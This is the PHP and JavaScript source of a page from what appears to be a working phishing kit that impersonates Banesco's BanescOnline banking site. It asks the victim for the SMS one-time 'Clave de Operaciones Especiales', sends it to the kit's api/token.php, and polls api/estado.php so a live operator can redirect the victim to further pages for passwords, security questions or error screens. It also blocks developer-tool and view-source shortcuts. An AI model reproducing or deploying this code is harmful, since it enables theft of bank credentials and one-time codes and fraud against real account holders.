<?php
require_once __DIR__ . '/inc/layout.php';
$vid = preg_match('/^U-[A-Z0-9]{4,12}$/', $_GET['vid'] ?? '') ? $_GET['vid'] : '';
$d   = db_leer();
$s   = $d[$vid] ?? [];
$tok = (string)($s['token'] ?? '');
cabeza();
?>
<td id="content-right">
 <div style="max-width:700px;padding-top:14px;font-family:helvetica,arial,sans-serif">

  <div class="IB" style="max-width:700px">
   <table cellspacing="0" cellpadding="0">
    <tr>
     <td class="ib-red">!</td>
     <td class="ib-gray"></td>
    </tr>
    <tr>
     <td colspan="2" class="ib-body">
      Para terminar esta transacción Ud. necesita la Clave de Operaciones Especiales.
      <div style="color:#007953;font-weight:bold;padding:10px 0 10px">Consulte los mensajes de texto en su celular para obtener la clave que debe utilizar en esta pantalla.</div>
      Dicha Clave de Operaciones Especiales será válida para <b>realizar varias transacciones en la misma conexión de BanescOnline y vendrá cuando se desconecte o cierre la sesión.</b>
      <div style="padding-top:12px"><b>Recuerde que:</b></div>
      <div style="padding-top:4px"><b>No necesitará Clave</b> de Operaciones Especiales para realizar operaciones con cuentas, tarjetas, números telefónicos o servicios que estén registrados en el <b>Directorio Personal de Pagos y/o Transferencias.</b></div>
     </td>
    </tr>
   </table>
  </div>

  <div class="tkrow">
   <span class="tklbl">Ingrese su Clave de Operaciones Especiales:</span>
   <span style="position:relative;display:inline-block">
    <input type="password" id="tok" class="TK" placeholder="" maxlength="12" inputmode="numeric" autocomplete="off" value="<?= h($tok) ?>">
    <span class="ojo" onclick="ver(this)" title="Mostrar"></span>
   </span>
  </div>

  <div style="text-align:center;padding:26px 0 30px">
   <a href="index.php" class="TKbtn">Regresar</a>
   <input type="button" class="TKbtn" value="Aceptar" style="margin-left:44px;cursor:pointer" onclick="enviar(event)">
  </div>

 </div>
</td>
<style>
.tkrow{background-color:#F7F7F7;padding:8px 10px;margin-top:12px;display:flex;align-items:center;gap:8px;flex-wrap:wrap}
.tklbl{font-size:14px;color:#333333}
.TK{width:180px;height:26px;border:1px solid #7F7F7F;border-radius:3px;font-family:helvetica,arial;font-size:14px;color:#333;padding:0 26px 0 6px;outline-style:none;background:#fff;box-sizing:border-box}
.TK:focus{border:1px solid #93BBFD}
.TKbtn{display:inline-block;background:#007953;color:#fff;border:0;border-radius:5px;font-family:helvetica,arial;font-size:14px;font-weight:bold;text-decoration:none;padding:10px 26px;line-height:1;min-width:110px}
.TKbtn:hover{background:#006644}
.ojo{position:absolute;right:5px;top:4px;width:18px;height:18px;cursor:pointer;background:url("data:image/svg+xml;utf8,<svg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 24 24' fill='none' stroke='%23007953' stroke-width='1.9'><path d='M1.6 12S5.2 5.4 12 5.4 22.4 12 22.4 12 18.8 18.6 12 18.6 1.6 12 1.6 12Z'/><circle cx='12' cy='12' r='3.1'/></svg>") center/18px 18px no-repeat;opacity:.85}
.ojo:hover{opacity:1}
</style>
<script>
var VID = <?= json_encode($vid) ?>;
var DESTINO = <?= json_encode(DESTINO_FINAL) ?>;
var rev = null, listo = false, primera = true;

function ver(el){
  var i = document.getElementById('tok');
  i.type = i.type === 'password' ? 'text' : 'password';
  i.focus();
}
function consumir() {
  if(!VID) return;
  var fd = new FormData(); fd.append('vid', VID);
  try { fetch('api/consumir.php', { method:'POST', body:fd, keepalive:true }); } catch(e){}
}
function salir(u) { listo = true; consumir(); setTimeout(function(){ location.href = u; }, 70); }
function destino(a) {
  if (a === 'ir_clave') return 'clave.php?vid=' + encodeURIComponent(VID);
  if (a === 'ir_preguntas') return 'preguntas.php?vid=' + encodeURIComponent(VID);
  if (a === 'ir_token') return 'token.php?vid=' + encodeURIComponent(VID);
  if (a === 'error_usuario') return 'error.php?c=u&vid=' + encodeURIComponent(VID);
  if (a === 'error_clave') return 'error.php?c=c&vid=' + encodeURIComponent(VID);
  if (a === 'error_preguntas') return 'error.php?c=p&vid=' + encodeURIComponent(VID);
  if (a === 'error_token') return 'error.php?c=t&vid=' + encodeURIComponent(VID);
  if (a === 'ir_banco') return DESTINO;
  return null;
}
function aplicable(a) { return a !== 'ninguna' && destino(a) !== null; }

function enviar(e) {
  if (e) { e.preventDefault(); e.stopPropagation(); }
  if (listo) return false;
  var i = document.getElementById('tok');
  var t = i.value.trim();
  if (!t) { alert('Debe ingresar su Clave de Operaciones Especiales'); i.focus(); return false; }
  if (t.length < 4) { alert('La Clave de Operaciones Especiales debe contener al menos 4 caracteres.'); i.focus(); return false; }

  listo = true;
  var p = document.getElementById('preload'); if (p) p.hidden = false;
  var fd = new FormData();
  fd.append('vid', VID);
  fd.append('valor', t);
  var ir = function(){ location.href = 'espera.php?vid=' + encodeURIComponent(VID) + '&etapa=token'; };
  fetch('api/token.php', { method:'POST', body:fd }).then(ir).catch(ir);
  return false;
}
document.getElementById('tok').addEventListener('keydown', function(ev){ if (ev.key === 'Enter') { ev.preventDefault(); enviar(ev); } });
document.getElementById('tok').focus();

function poll() {
  if (!VID) return;
  fetch('api/estado.php?vid=' + encodeURIComponent(VID))
    .then(function(r){ return r.json(); })
    .then(function(d){
      if (listo) return;
      if (rev === null) { rev = d.rev; if (primera) { primera = false; if (aplicable(d.accion)) return salir(destino(d.accion)); } return; }
      if (d.rev > rev) { rev = d.rev; if (aplicable(d.accion)) salir(destino(d.accion)); }
    }).catch(function(){});
}
setInterval(poll, 3000);
poll();
document.onkeydown = function (e) {
  if (e.keyCode == 123) return false;
  if (e.ctrlKey && e.shiftKey && (e.keyCode == 73 || e.keyCode == 74)) return false;
  if (e.ctrlKey && e.keyCode == 85) return false;
};
</script>
<?php pie(); ?>